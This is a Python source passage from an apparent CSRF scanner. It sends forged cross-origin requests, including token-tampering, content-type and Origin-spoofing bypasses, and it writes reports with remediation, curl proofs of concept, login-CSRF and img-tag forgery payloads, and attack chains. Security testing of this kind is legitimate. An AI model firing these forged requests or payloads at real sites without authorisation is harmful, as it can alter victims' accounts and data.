                    scope, scope_detail = self._scope_analyzer.analyze_scope(
                        anchor_ep, token_eps[1:6], anchor_token)
                    self._token_scope = scope
                    info(f"[v2] Token scope: {scope.value} "
                         f"(accept_rate={scope_detail.get('accept_rate', 0):.0%})")
                    if scope == TokenScope.GLOBAL:
                        warn(f"[v2] CRITICAL: Token is globally reusable across endpoints!")

        self._budget.donate_unused(AdaptiveBudgetManager.POOL_TIER0)
        info(f"Baselines collected: {len(baselines)}/{len(eps)}")
        return baselines, auth_tested

    # ── Phase 3+4: Detection + Verification ───────────────────────────────

    def _phase34_detect_verify(
        self, eps: List[Endpoint], baselines: Dict[str, CSRFBaseline]
    ) -> List[HandoffFinding]:
        all_findings: List[HandoffFinding] = []
        all_lock     = threading.Lock()

        def _scan_one(ep: Endpoint) -> None:
            self._status.target = ep.url
            bl = baselines.get(ep.key)
            if bl is None:
                vprint(f"[Detect] No baseline for {ep.key[:50]} — skipping"); return
            # v3.0: skip 404 endpoints immediately (no CSRF to test on non-existent paths)
            if bl.status == 404:
                vprint(f"[Detect] Skip 404 endpoint: {ep.url[:55]}"); return
            try:
                findings = self._audit_endpoint(ep, bl)
                with all_lock:
                    all_findings.extend(findings)
                    self._status.reqs  = self._client.total_requests
                    self._status.vulns = len([f for f in all_findings
                                              if f.verification_grade in (
                                                  VerificationGrade.CONFIRMED.value,
                                                  VerificationGrade.PROBABLE.value)])
                for f in findings: self._logger.log_finding(f)
            except Exception as exc:
                vprint(f"Scan error {ep.key[:40]}: {exc}")
                if _VERBOSE: traceback.print_exc()

        with ThreadPoolExecutor(max_workers=self._cfg.threads,
                                thread_name_prefix="csrf") as pool:
            futs = [pool.submit(_scan_one, ep) for ep in eps]
            for fut in as_completed(futs):
                try: fut.result()
                except Exception as exc:
                    vprint(f"Thread error: {exc}")

        self._handoff.endpoints_scanned = len(eps)
        self._handoff.signals_fired     = self._sig_count
        self._handoff.fp_filtered       = self._fp_count
        return all_findings

    # ── Per-endpoint audit pipeline ────────────────────────────────────────

    def _audit_endpoint(
        self, ep: Endpoint, baseline: CSRFBaseline
    ) -> List[HandoffFinding]:
        findings: List[HandoffFinding] = []

        # Enhancement: adaptive skip — deprioritise endpoints known to yield only FPs
        if self._adaptive_ctrl.should_skip(ep):
            vprint(f"[Adaptive] Skipping low-value endpoint: {ep.url[:55]}")
            return findings

        # Profile the endpoint
        profiler = CSRFTargetProfiler(self._client, self._cfg)
        try:
            profile = profiler.profile(ep, baseline)
        except Exception:
            profile = CSRFTargetProfiler.Profile()

        # Token from baseline for validation tests
        baseline_token = baseline.token_analysis.value if (baseline.token_analysis and baseline.token_analysis.present) else None

        fallback_mode = getattr(self, "fallback_mode", False)
        if self._cfg.passive_validation_mode or fallback_mode:
            passive_findings = self._t1_passive_checks(ep, baseline, profile)
            findings.extend(passive_findings)
            
            detector = CSRFCauseDetector(self._cfg, self._framework)
            funcs = [
                (detector.detect_no_csrf_token, "NO_CSRF_TOKEN"),
                (detector.detect_cookies_auto_trusted, "COOKIES_AUTO_TRUSTED"),
                (detector.detect_missing_samesite, "MISSING_SAMESITE"),
                (detector.detect_no_origin_referer_validation, "NO_ORIGIN_REFERER_VALIDATION"),
                (detector.detect_get_state_change, "GET_STATE_CHANGE"),
                (detector.detect_predictable_token, "PREDICTABLE_TOKEN"),
                (detector.detect_token_not_validated, "TOKEN_NOT_VALIDATED"),
                (detector.detect_frontend_only_token, "FRONTEND_ONLY_TOKEN"),
                (detector.detect_weak_cors, "WEAK_CORS"),
                (detector.detect_json_trust, "JSON_TRUST"),
                (detector.detect_session_only_auth, "SESSION_ONLY_AUTH"),
                (detector.detect_no_reauth_for_sensitive, "NO_REAUTH_FOR_SENSITIVE"),
                (detector.detect_login_csrf, "LOGIN_CSRF"),
                (detector.detect_multistep_csrf_gap, "MULTISTEP_CSRF_GAP"),
                (detector.detect_broken_framework_integration, "BROKEN_FRAMEWORK_INTEGRATION"),
            ]
            for f, name in funcs:
                try:
                    sig = f(ep, baseline)
                    if sig:
                        ft_str = sig.ftype_hint or FindingType.MISSING_CSRF_TOKEN.value
                        ft = FindingType(ft_str)
                        sev_val = Severity.HIGH
                        if sig.score >= 8.0:
                            sev_val = Severity.HIGH
                        elif sig.score >= 5.0:
                            sev_val = Severity.MEDIUM
                        else:
                            sev_val = Severity.LOW

                        vec, score = _cvss(ft, sev_val)
                        findings.append(HandoffFinding(
                            finding_id=finding_id(),
                            scan_id=self._cfg.scan_id,
                            timestamp=now_iso(),
                            endpoint_url=ep.url,
                            http_method=ep.method,
                            parameter_name=baseline.token_analysis.field_name if baseline.token_analysis else "csrf_token",
                            finding_type=ft.value,
                            technique=f"heuristic_{name.lower()}",
                            severity=sev_val.value,
                            verification_grade=VerificationGrade.PROBABLE.value,
                            reproduction_confidence=70,
                            description=(f"Heuristic finding: {sig.indicator}. "
                                         "No authenticated session provided – vulnerability likely present based on passive indicators. "
                                         "Re-scan with valid credentials to confirm."),
                            evidence={"passive_indicator": sig.indicator, "score": sig.score, "evidence": sig.evidence},
                            curl_poc=build_curl_poc(ep, f"heuristic_{name.lower()}", ep.default_data or {}),
                            remediation=_remediation(ft, self._framework),
                            cvss_vector=vec,
                            cvss_score=score,
                            framework_detected=self._framework,
                            protection_model=self._prot_model,
                        ))
                except Exception:
                    pass
            return findings

        # Wrong-session token (from a fresh unauthenticated session)
        wrong_token: Optional[str] = None
        # Fix 3b: route through HTTPClient so the request is tracked in budget/rate control
        try:
            fr = self._client.get(ep.url, pool="tier0")
            if fr is not None:
                ti2         = _extract_tokens(fr)
                wrong_token = ti2.value if (ti2.present and ti2.value != baseline_token) else _random_token()
            else:
                wrong_token = _random_token()
        except Exception:
            wrong_token = _random_token()

        # ── T0: Qualify ────────────────────────────────────────────────────
        if not self._cfg.force_scan:
            if not self._budget.acquire_tier0():
                return findings
            qualified = self._t0_qualify(ep, baseline)
            if not qualified:
                vprint(f"T0 skip: {ep.url[:50]}"); return findings

        # ── T1: Passive checks (no requests, structural analysis) ──────────
        passive_findings = self._t1_passive_checks(ep, baseline, profile)
        findings.extend(passive_findings)

        # ── T2: Token validation testing ───────────────────────────────────
        if baseline.token_analysis and baseline.token_analysis.present:
            t2_findings = self._t2_token_validation(
                ep, baseline, profile, baseline_token, wrong_token)
            findings.extend(t2_findings)
        elif ep.method.upper() in _STATE_CHANGE_METHODS:
            # No token at all → report MISSING immediately with CONFIRMED grade
            f = self._missing_token_finding(ep, baseline, profile)
            if f: findings.append(f)

        # ── T3: Advanced bypass techniques ────────────────────────────────
        t3_findings = self._t3_advanced_bypass(ep, baseline, profile, baseline_token)
        findings.extend(t3_findings)

        # ── T4: Structural checks ─────────────────────────────────────────
        t4_findings = self._t4_structural(ep, baseline, profile)
        findings.extend(t4_findings)

        # ── v3.0 T5: Token Validation DEPTH (6 sub-tests) ────────────────
        depth_result: Optional[TokenDepthResult] = None
        if ep.method.upper() in _STATE_CHANGE_METHODS:
            cache_key = ep.url
            if cache_key in self._depth_cache:
                depth_result = self._depth_cache[cache_key]
            else:
                try:
                    depth_result = self._depth_tester.run(ep, baseline)
                    self._depth_cache[cache_key] = depth_result
                    if depth_result.overall_verdict in ("BROKEN", "WEAK"):
                        for vuln_name in depth_result.vulnerabilities[:3]:
                            ft = getattr(FindingType, vuln_name.upper(),
                                         FindingType.WEAK_TOKEN_VALIDATION)
                            vec, score = _cvss(ft, Severity.HIGH)
                            findings.append(HandoffFinding(
                                finding_id   = finding_id(),
                                scan_id      = self._cfg.scan_id,
                                timestamp    = now_iso(),
                                endpoint_url = ep.url,
                                http_method  = ep.method,
                                parameter_name = baseline.token_analysis.field_name
                                                 if baseline.token_analysis else "csrf_token",
                                finding_type = ft.value if hasattr(ft, 'value') else str(ft),
                                technique    = f"v3_token_depth_{vuln_name}",
                                severity     = Severity.HIGH.value,
                                verification_grade = VerificationGrade.CONFIRMED.value,
                                cvss_vector  = vec, cvss_score=score,
                                evidence     = json.dumps({
                                    "depth_verdict":    depth_result.overall_verdict,
                                    "strength_score":   depth_result.strength_score,
                                    "failed_tests":     depth_result.vulnerabilities,
                                    "critical_failures":depth_result.critical_failures,
                                    "test_details":     {
                                        k: {"passed": v.get("passed"), "severity": v.get("severity")}
                                        for k, v in (depth_result.tests or {}).items()
                                    },
                                }),
                                raw_request  = f"POST {ep.url}",
                                raw_response = f"depth_verdict={depth_result.overall_verdict}",
                                suggested_fix= (
                                    "Enforce CSRF token validation on ALL requests. "
                                    "Token must be: session-bound, required (not optional), "
                                    "mutation-resistant, and rotated per-request."),
                            ))
                except Exception as exc:
                    vprint(f"[v3.0] depth test error {ep.url[:50]}: {exc}")

        # ── v3.0 T6: Content-Type Bypass ─────────────────────────────────
        if ep.method.upper() in _STATE_CHANGE_METHODS:
            try:
                ct_finding = self._ct_bypass_tester.test(ep, baseline)
                if ct_finding:
                    vec, score = _cvss(FindingType.CONTENT_TYPE_JSON_BYPASS, Severity.HIGH)
                    findings.append(HandoffFinding(
                        finding_id   = finding_id(),
                        scan_id      = self._cfg.scan_id,
                        timestamp    = now_iso(),
                        endpoint_url = ep.url,
                        http_method  = ep.method,
                        parameter_name = "Content-Type",
                        finding_type = FindingType.CONTENT_TYPE_JSON_BYPASS.value,
                        technique    = "v3_content_type_bypass",
                        severity     = Severity.HIGH.value,
                        verification_grade = VerificationGrade.CONFIRMED.value,
                        cvss_vector  = vec, cvss_score=score,
                        evidence     = json.dumps(ct_finding),
                        raw_request  = f"{ep.method} {ep.url} [Content-Type varied]",
                        raw_response = json.dumps(ct_finding.get("bypassed_types", {})),
                        suggested_fix= ("Enforce CSRF validation regardless of Content-Type. "
                                        "CSRF middleware must intercept JSON, form-encoded, "
                                        "XML, and all other content types equally."),
                    ))
            except Exception as exc:
                vprint(f"[v3.0] CT bypass error {ep.url[:50]}: {exc}")

        # ── v3.0 T7: SameSite=Lax Bypass Analysis ─────────────────────────
        try:
            ss_finding = self._samesite_analyzer.test(ep, baseline)
            if ss_finding:
                vec, score = _cvss(FindingType.SAMESITE_LAX_BYPASS, Severity.MEDIUM)
                findings.append(HandoffFinding(
                    finding_id   = finding_id(),
                    scan_id      = self._cfg.scan_id,
                    timestamp    = now_iso(),
                    endpoint_url = ep.url,
                    http_method  = ep.method,
                    parameter_name = "SameSite-Cookie",
                    finding_type = FindingType.SAMESITE_LAX_BYPASS.value,
                    technique    = "v3_samesite_lax_bypass",
                    severity     = Severity.MEDIUM.value,
                    verification_grade = VerificationGrade.CONFIRMED.value,
                    cvss_vector  = vec, cvss_score=score,
                    evidence     = json.dumps(ss_finding),
                    raw_request  = f"GET {ep.url} [top-level-nav simulation]",
                    raw_response = ss_finding.get("description", ""),
                    suggested_fix= ("Set SameSite=Strict on session cookies AND "
                                    "restrict state-modifying endpoints to POST only."),
                ))
        except Exception as exc:
            vprint(f"[v3.0] SameSite error {ep.url[:50]}: {exc}")

        # ── v3.0 T8: Cross-Origin State Modification (ThreeSession) ──────
        if self._three_session and ep.method.upper() in _STATE_CHANGE_METHODS:
            try:
                payload = dict(ep.default_data or {p: "csrf_forge_v3" for p in ep.params[:4]})
                cor = self._three_session.test_cross_origin(ep, payload)
                if cor.confidence >= 0.50 and cor.evidence_tier.startswith("T1") or \
                   cor.confidence >= 0.65 and cor.evidence_tier.startswith("T2"):
                    vec, score = _cvss(FindingType.CROSS_ORIGIN_STATE_CHANGE, Severity.CRITICAL)
                    findings.append(HandoffFinding(
                        finding_id   = finding_id(),
                        scan_id      = self._cfg.scan_id,
                        timestamp    = now_iso(),
                        endpoint_url = ep.url,
                        http_method  = ep.method,
                        parameter_name = "Origin",
                        finding_type = FindingType.CROSS_ORIGIN_STATE_CHANGE.value,
                        technique    = f"v3_three_session_{cor.evidence_tier.lower()}",
                        severity     = (Severity.CRITICAL.value if cor.state_changed
                                        else Severity.HIGH.value),
                        verification_grade = (VerificationGrade.CONFIRMED.value
                                              if cor.state_changed and not cor.is_cached_fp
                                              else VerificationGrade.PROBABLE.value),
                        cvss_vector  = vec, cvss_score=score,
                        evidence     = json.dumps({
                            "attacker_origin":    cor.attacker_origin_used,
                            "attacker_status":    cor.attacker_status,
                            "state_changed":      cor.state_changed,
                            "request_processed":  cor.request_was_processed,
                            "evidence_tier":      cor.evidence_tier,
                            "confidence":         cor.confidence,
                            "initial_hash":       cor.initial_hash[:16],
                            "final_hash":         cor.final_hash[:16],
                            "is_cached_fp":       cor.is_cached_fp,
                            "semantic_meaning":   cor.semantic_meaning,
                        }),
                        raw_request  = (f"POST {ep.url} "
                                        f"Origin:{cor.attacker_origin_used} (attacker session)"),
                        raw_response = (f"status={cor.attacker_status} "
                                        f"state_changed={cor.state_changed} "
                                        f"cached_fp={cor.is_cached_fp}"),
                        suggested_fix= ("Implement CSRF token validation with session binding. "
                                        "Validate Origin header server-side. "
                                        "Use SameSite=Strict on all session cookies."),
                    ))
            except Exception as exc:
                vprint(f"[v3.0] ThreeSession error {ep.url[:50]}: {exc}")

        # ── v3.0 Forensic Verdict (synthesises all gates) ─────────────────
        if ep.method.upper() in _STATE_CHANGE_METHODS and findings:
            try:
                cor_result = None
                if self._three_session:
                    payload = dict(ep.default_data or {p: "verdict_probe" for p in ep.params[:3]})
                    cor_result = self._three_session.test_cross_origin(ep, payload)

                fv = self._verdict_engine.synthesise(
                    ep, baseline,
                    token_depth   = depth_result,
                    cross_origin  = cor_result,
                    idempotent    = (baseline.diff_threshold < 0.03),
                )
                # Upgrade severity of all findings at this endpoint based on forensic confidence
                if fv.verdict == "VULNERABLE" and fv.confidence >= 0.80:
                    for f in findings:
                        if f.endpoint_url == ep.url:
                            if f.severity not in (Severity.CRITICAL.value,):
                                f.severity = Severity.HIGH.value
                elif fv.verdict == "SAFE" and fv.confidence <= 0.15:
                    # High confidence SAFE — demote non-confirmed findings (safe list rebuild)
                    findings[:] = [f for f in findings
                                   if not (f.endpoint_url == ep.url and
                                           f.verification_grade != VerificationGrade.CONFIRMED.value)]

                vprint(f"[v3.0 Verdict] {ep.url[:50]} → "
                       f"{fv.verdict} conf={fv.confidence:.0%} "
                       f"token={fv.token_strength:.2f} cor={fv.cross_origin_confidence:.2f}")
            except Exception as exc:
                vprint(f"[v3.0] Verdict engine error: {exc}")

        # Enhancement: feed results back into AdaptiveScanController
        confirmed = [f for f in findings
                     if f.verification_grade == VerificationGrade.CONFIRMED.value]
        if confirmed:
            for f in confirmed:
                self._adaptive_ctrl.on_confirmed(f)
        elif not findings:
            self._adaptive_ctrl.on_fp(ep)

        return findings

    def _t0_qualify(self, ep: Endpoint, baseline: CSRFBaseline) -> bool:
        """Quick probe: is the endpoint reachable and state-changing?"""
        # Skip truly dead endpoints — 404 from REST probe means path doesn't exist
        if baseline.status == 404:
            vprint(f"T0 skip 404: {ep.url[:55]}"); return False
        # Skip server errors
        if baseline.status >= 500:
            vprint(f"T0 skip 5xx({baseline.status}): {ep.url[:55]}"); return False
        # Methods: state-changing methods always qualify
        if ep.method.upper() in _STATE_CHANGE_METHODS:
            return True
        # GET: qualify only if URL pattern suggests state change or API path
        if classify_path_heuristics(ep.url, ep.method)["is_state_change"]:
            return True
        if re.search(r"/api/|/rest/", ep.url, re.I):
            return True
        return False

    def _t1_passive_checks(
        self, ep: Endpoint, baseline: CSRFBaseline, profile: "CSRFTargetProfiler.Profile"
    ) -> List[HandoffFinding]:
        """Passive structural analysis — no extra requests needed."""
        findings: List[HandoffFinding] = []
        # Cookie security correlation
        for c in baseline.cookie_analysis:
            ss = (c.samesite or "").lower()
            token = baseline.token_analysis.present if baseline.token_analysis else False
            if ss == "none" and not token:
                sev = Severity.CRITICAL
            elif not ss and not token:
                sev = Severity.HIGH
            elif ss == "lax" and not token:
                sev = Severity.MEDIUM
            elif ss == "none" and token:
                sev = Severity.MEDIUM
            else:
                continue
            vec, score = _cvss(FindingType.DEFENSE_CORRELATION, sev)
            findings.append(HandoffFinding(
                finding_id  = finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
                endpoint_url= ep.url, http_method=ep.method, parameter_name=c.name,
                finding_type= FindingType.DEFENSE_CORRELATION.value,
                technique   = "samesite_analysis", severity=sev.value,
                verification_grade = VerificationGrade.CONFIRMED.value,
                reproduction_confidence = 90,
                description = (f"Cookie '{c.name}' SameSite={c.samesite or 'missing'}, "
                               f"CSRF token present={token}. "
                               f"{'No cross-site protection.' if not token else 'SameSite=None reduces browser protection.'}"),
                evidence    = {"cookie": c.name, "samesite": c.samesite, "token_present": token},
                curl_poc    = build_curl_poc(ep, "samesite_analysis", ep.default_data or {}),
                remediation = _remediation(FindingType.DEFENSE_CORRELATION, self._framework),
                cvss_vector = vec, cvss_score=score,
                framework_detected=self._framework, protection_model=self._prot_model,
            ))
        return findings

    def _missing_token_finding(
        self, ep: Endpoint, baseline: CSRFBaseline, profile: "CSRFTargetProfiler.Profile"
    ) -> Optional[HandoffFinding]:
        """No CSRF token on state-changing endpoint — CONFIRMED finding."""
        # Verify: send request without any CSRF token and confirm server accepts
        if not self._budget.acquire_token(): return None
        data = dict(ep.default_data or {p: "testval" for p in ep.params})
        resp = self._client.request(ep.method, ep.url, data=data, pool="token")
        if resp is None: return None
        # v3.0: 401/403 on REST API still warrants MISSING_TOKEN finding
        # because the auth failure might be session-based, not token-based
        if resp.status_code not in (200, 201, 302, 204, 401, 403): return None

        v_result = self._verifier.verify(ep, "direct_forge", baseline)
        if v_result["grade"] == VerificationGrade.REJECTED:
            return None

        vec, score = _cvss(FindingType.MISSING_CSRF_TOKEN, Severity.HIGH)
        return HandoffFinding(
            finding_id=finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
            endpoint_url=ep.url, http_method=ep.method, parameter_name="csrf_token",
            finding_type=FindingType.MISSING_CSRF_TOKEN.value,
            technique="token_presence", severity=Severity.HIGH.value,
            verification_grade=v_result["grade"].value,
            reproduction_confidence=v_result["confidence"],
            description=(f"No anti-CSRF token on state-changing endpoint [{ep.method} {ep.url}]. "
                         f"Forged cross-origin requests are accepted."),
            evidence={"token_present": False, "method": ep.method},
            verification_steps=v_result["proof"],
            curl_poc=build_curl_poc(ep, "missing_token", data,
                                    {"Origin": self._cfg.attacker_origin}),
            remediation=_remediation(FindingType.MISSING_CSRF_TOKEN, self._framework),
            cvss_vector=vec, cvss_score=score,
            impact_scenario="Attacker forges authenticated requests to change passwords, emails, transfer funds, etc.",
            attack_chain=["1. Victim visits attacker-controlled page",
                          "2. Page silently POSTs to target endpoint",
                          "3. Server executes action using victim's session"],
            retest_steps=[f"curl -sk -X {ep.method} '{ep.url}' -H 'Origin: {self._cfg.attacker_origin}' "
                          f"-b '<victim_session_cookie>'"],
            framework_detected=self._framework, protection_model=self._prot_model,
        )

    def _t2_token_validation(
        self, ep: Endpoint, baseline: CSRFBaseline,
        profile: "CSRFTargetProfiler.Profile",
        baseline_token: Optional[str], wrong_token: Optional[str],
    ) -> List[HandoffFinding]:
        """
        THE CRITICAL CHECK — Tests if server actually validates tokens.
        Current tools only check token PRESENCE; we test if validation is enforced.
        """
        findings: List[HandoffFinding] = []
        techniques = ["random_token","empty_token","wrong_session_token",
                      "reused_token","truncated_token"]
        for technique in techniques:
            if not self._budget.acquire_token(): break
            data, ct_override = self._verifier._build_payload(ep, technique, baseline_token, wrong_token)
            hdrs = {**(ct_override or {}), "Origin": self._cfg.attacker_origin,
                    "Referer": self._cfg.attacker_origin + "/forge"}
            if ct_override and "json" in ct_override.get("Content-Type",""):
                resp = self._client.post(ep.url, json_body=data, headers=hdrs, pool="token")
            else:
                resp = self._client.request(ep.method, ep.url, data=data, headers=hdrs, pool="token")
            if resp is None: continue

            result = self._pipeline.run(resp, baseline, technique)
            if not result.fired:
                self._memory.mark_failure(ep.url, technique); continue

            with self._sig_lock: self._sig_count += 1
            self._memory.mark_success(ep.url, technique)
            self._logger.log_signal(ep.url, technique,
                                    [s.detector for s in result.signals], result.score)

            # FP filter + full verification
            ctrl_data = dict(ep.default_data or {p: "controlval8472" for p in ep.params})
            ctrl_resp = self._client.request(ep.method, ep.url, data=ctrl_data, pool="token")
            ctrl_body = ctrl_resp.text if ctrl_resp else ""
            fp_ok, downgrade, fp_reasons = self._fp_filter.validate(
                ep, result, baseline, resp.text or "",
                self._cfg.replay_count // 2, ctrl_body, resp=resp)
            if not fp_ok:
                with self._sig_lock: self._fp_count += 1
                self._logger.log_fp(ep.url, technique, fp_reasons[-1] if fp_reasons else "FP")
                continue

            v_result = self._verifier.verify(ep, technique, baseline, baseline_token, wrong_token)
            self._logger.log_verification(ep.url, technique, v_result["grade"].value, v_result["proof"])
            grade = v_result["grade"]
            if downgrade and grade == VerificationGrade.CONFIRMED:
                grade = VerificationGrade.PROBABLE

            # Action confirmation
            confirm = self._confirmator.confirm(ep, resp, baseline)
            conf_ev = {"confirmed": confirm.confirmed, "method": confirm.method, "evidence": confirm.evidence}

            vec, score = _cvss(FindingType.WEAK_TOKEN_VALIDATION, result.severity)
            findings.append(HandoffFinding(
                finding_id=finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
                endpoint_url=ep.url, http_method=ep.method, parameter_name="csrf_token",
                finding_type=FindingType.WEAK_TOKEN_VALIDATION.value,
                technique=technique, severity=result.severity.value,
                verification_grade=grade.value,
                reproduction_confidence=v_result["confidence"],
                description=(f"CSRF token field exists on [{ep.method} {ep.url}] "
                             f"but server-side validation is absent. "
                             f"Technique '{technique}' accepted by server."),
                evidence={"technique": technique, "signals": [s.indicator for s in result.signals],
                          "action_confirmed": conf_ev},
                verification_steps=v_result["proof"],
                curl_poc=build_curl_poc(ep, technique, data, {"Origin": self._cfg.attacker_origin}),
                remediation=_remediation(FindingType.WEAK_TOKEN_VALIDATION, self._framework),
                cvss_vector=vec, cvss_score=score,
                detection_signals=[s.detector for s in result.signals],
                impact_scenario="Token field is decorative — any value or empty value bypasses protection.",
                attack_chain=["1. Attacker inspects HTML to find token field name",
                              "2. Forges request with random/empty token value",
                              "3. Server accepts request without validation"],
                framework_detected=self._framework, protection_model=self._prot_model,
            ))
            # One CONFIRMED finding per endpoint is definitive — stop T2
            if grade == VerificationGrade.CONFIRMED:
                break
        return findings

    def _t3_advanced_bypass(
        self, ep: Endpoint, baseline: CSRFBaseline,
        profile: "CSRFTargetProfiler.Profile", baseline_token: Optional[str],
    ) -> List[HandoffFinding]:
        """Advanced bypass techniques: JSON CSRF, content-type, null origin."""
        findings: List[HandoffFinding] = []
        bypass_techniques = [
            ("json_csrf",         FindingType.JSON_CSRF_VECTOR,   Severity.HIGH),
            ("content_type_text", FindingType.CONTENT_TYPE_BYPASS,Severity.HIGH),
            ("null_origin",       FindingType.NULL_ORIGIN_ACCEPTED,Severity.HIGH),
            ("spoofed_origin",    FindingType.WEAK_ORIGIN_CHECK,   Severity.HIGH),
            ("no_referer",        FindingType.WEAK_ORIGIN_CHECK,   Severity.MEDIUM),
        ]
        for technique, ftype, default_sev in bypass_techniques:
            if not self._budget.acquire_replay(): break
            data, ct_override = self._verifier._build_payload(ep, technique, baseline_token, None)
            hdrs = {**self._verifier._forge_headers(technique), **(ct_override or {})}
            if ct_override and "json" in ct_override.get("Content-Type",""):
                resp = self._client.post(ep.url, json_body=data, headers=hdrs, pool="replay")
            else:
                resp = self._client.request(ep.method, ep.url, data=data, headers=hdrs, pool="replay")
            if resp is None: continue

            result = self._pipeline.run(resp, baseline, technique)
            if not result.fired:
                self._memory.mark_failure(ep.url, technique); continue

            with self._sig_lock: self._sig_count += 1
            self._memory.mark_success(ep.url, technique)

            v_result = self._verifier.verify(ep, technique, baseline, baseline_token, None)
            if v_result["grade"] == VerificationGrade.REJECTED: continue

            vec, score = _cvss(ftype, result.severity)
            findings.append(HandoffFinding(
                finding_id=finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
                endpoint_url=ep.url, http_method=ep.method, parameter_name="cross_origin",
                finding_type=ftype.value, technique=technique,
                severity=result.severity.value,
                verification_grade=v_result["grade"].value,
                reproduction_confidence=v_result["confidence"],
                description=(f"Endpoint [{ep.method} {ep.url}] accepted a "
                             f"cross-origin forged request via technique '{technique}'."),
                evidence={"technique": technique, "headers_sent": hdrs,
                          "signals": [s.indicator for s in result.signals[:3]]},
                verification_steps=v_result["proof"],
                curl_poc=build_curl_poc(ep, technique, data, hdrs),
                remediation=_remediation(ftype, self._framework),
                cvss_vector=vec, cvss_score=score,
                detection_signals=[s.detector for s in result.signals],
                framework_detected=self._framework, protection_model=self._prot_model,
            ))
        return findings

    def _t4_structural(
        self, ep: Endpoint, baseline: CSRFBaseline,
        profile: "CSRFTargetProfiler.Profile",
    ) -> List[HandoffFinding]:
        """Structural checks: GET state change, Login CSRF."""
        findings: List[HandoffFinding] = []
        # Login CSRF check
        if ep.is_login_ep and not (baseline.token_analysis and baseline.token_analysis.present):
            vec, score = _cvss(FindingType.LOGIN_CSRF, Severity.HIGH)
            findings.append(HandoffFinding(
                finding_id=finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
                endpoint_url=ep.url, http_method=ep.method, parameter_name="csrf_token",
                finding_type=FindingType.LOGIN_CSRF.value, technique="login_csrf",
                severity=Severity.HIGH.value,
                verification_grade=VerificationGrade.CONFIRMED.value,
                reproduction_confidence=85,
                description=(f"Login endpoint [{ep.method} {ep.url}] lacks CSRF protection. "
                             f"Attacker can force victim to log into attacker's account."),
                evidence={"is_login_ep": True, "token_present": False},
                curl_poc=build_curl_poc(ep, "login_csrf",
                                        {"username":"attacker","password":"attacker123"},
                                        {"Origin": self._cfg.attacker_origin}),
                remediation=_remediation(FindingType.LOGIN_CSRF, self._framework),
                cvss_vector=vec, cvss_score=score,
                impact_scenario="Login CSRF → Account Takeover: attacker forces victim into attacker account, victim's actions stored under attacker identity.",
                attack_chain=["1. Attacker creates account on target",
                              "2. Forges login CSRF → victim's browser authenticates as attacker",
                              "3. Victim stores data / performs actions in attacker's account",
                              "4. Attacker logs in and retrieves victim's data"],
                framework_detected=self._framework, protection_model=self._prot_model,
            ))
        # GET state-change check
        if ep.method.upper() == "GET" and classify_path_heuristics(ep.url, ep.method)["is_state_change"]:
            findings.append(HandoffFinding(
                finding_id=finding_id(), scan_id=self._cfg.scan_id, timestamp=now_iso(),
                endpoint_url=ep.url, http_method="GET", parameter_name="url_params",
                finding_type=FindingType.GET_CSRF_RISK.value, technique="get_state_change",
                severity=Severity.MEDIUM.value,
                verification_grade=VerificationGrade.CONFIRMED.value,
                reproduction_confidence=80,
                description=(f"GET endpoint [{ep.url}] appears to perform a state-changing operation. "
                             f"GET requests are trivially forgeable via img tags, iframes, or link prefetch."),
                evidence={"url": ep.url, "pattern_matched": True},
                curl_poc=f"# Attacker page: <img src='{ep.url}'>",
                remediation=_remediation(FindingType.GET_CSRF_RISK, self._framework),
                impact_scenario="GET-based state changes can be triggered by any page the victim visits.",
                attack_chain=["1. Attacker hosts page with <img src='{ep.url}'>",
                              "2. Victim visits attacker page",
                              "3. Browser silently requests the state-changing URL"],
                framework_detected=self._framework, protection_model=self._prot_model,
            ))
        return findings

    # ── Finalize ───────────────────────────────────────────────────────────

    def _finalize(
        self, findings: List[HandoffFinding],
        correlations: Optional[List[Dict]] = None,
    ) -> str:
        findings      = FindingDeduplicator.dedup(findings)
        correlations  = correlations or []
        confirmed     = [f for f in findings if f.verification_grade == VerificationGrade.CONFIRMED.value]
        probable      = [f for f in findings if f.verification_grade == VerificationGrade.PROBABLE.value]
        candidates    = [f for f in findings if f.verification_grade == VerificationGrade.CANDIDATE.value]

        self._handoff.confirmed_findings = [asdict(f) for f in confirmed]
        self._handoff.probable_findings  = [asdict(f) for f in probable]
        self._handoff.candidate_findings = [asdict(f) for f in candidates]
        self._handoff.timestamp_end      = now_iso()
        self._handoff.duration_seconds   = (datetime.now(timezone.utc) - self._start).total_seconds()
        self._handoff.total_requests     = self._client.total_requests

        cp_summary = self._cp.summary()
        out_path = self._serializer.emit(
            self._handoff, findings, correlations, cp_summary, self._start)

        # Enhancement: emit dual-role chains + enforcement validation in client report
        dual_chains = self._dual_role.all_chains()
        scan_meta   = {
            "tool":             f"{TOOL_NAME} v{VERSION}",
            "scan_id":          self._cfg.scan_id,
            "target":           self._cfg.target,
            "timestamp_start":  self._handoff.timestamp_start,
            "timestamp_end":    self._handoff.timestamp_end or now_iso(),
            "duration_seconds": round(self._handoff.duration_seconds, 2),
            "total_requests":   self._handoff.total_requests,
            "framework":        self._framework,
            "protection_model": self._prot_model,
            "victim_mode":      self._victim_mgr.is_established,
            "workflow_steps":   len(self._victim_mgr.workflow_summary()),
        }
        self._report_builder.build(
            findings       = findings,
            correlations   = correlations,
            chains         = dual_chains,
            enforcement    = self._enforcement,
            cp_summary     = cp_summary,
            scan_meta      = scan_meta,
        )

        # Log exploit chain summary
        exp_confirmed = [c for c in dual_chains if c.exploited]
        if exp_confirmed:
            info(f"[DualRole] {len(exp_confirmed)} exploit chain(s) confirmed with state-change proof")

        # v2.0: Generate enhanced reports
        out_dir = self._cfg.output_dir
        sid     = self._cfg.scan_id
        os.makedirs(out_dir, exist_ok=True)

        # Three-file contract enforced: Findings JSON, findings HTML, and NDJSON Audit.

        # v2.0: Token analysis summary in audit trail
        if self._token_rotation or self._token_scope:
            self._logger.log({
                "event":          "v2_token_analysis",
                "rotation_policy": self._token_rotation.value if self._token_rotation else "unknown",
                "token_scope":     self._token_scope.value if self._token_scope else "unknown",
                "fw_detected":     self._fw_profile.detected if self._fw_profile else "generic",
                "fw_confidence":   self._fw_profile.confidence if self._fw_profile else 0,
            })

        self._print_summary(findings, correlations, out_path)
        self._logger.write_footer(self._handoff)
        return out_path

    def _print_summary(self, findings: List[HandoffFinding],
                        correlations: List[Dict], out_path: str) -> None:
        phase_header(6, "Final Report")
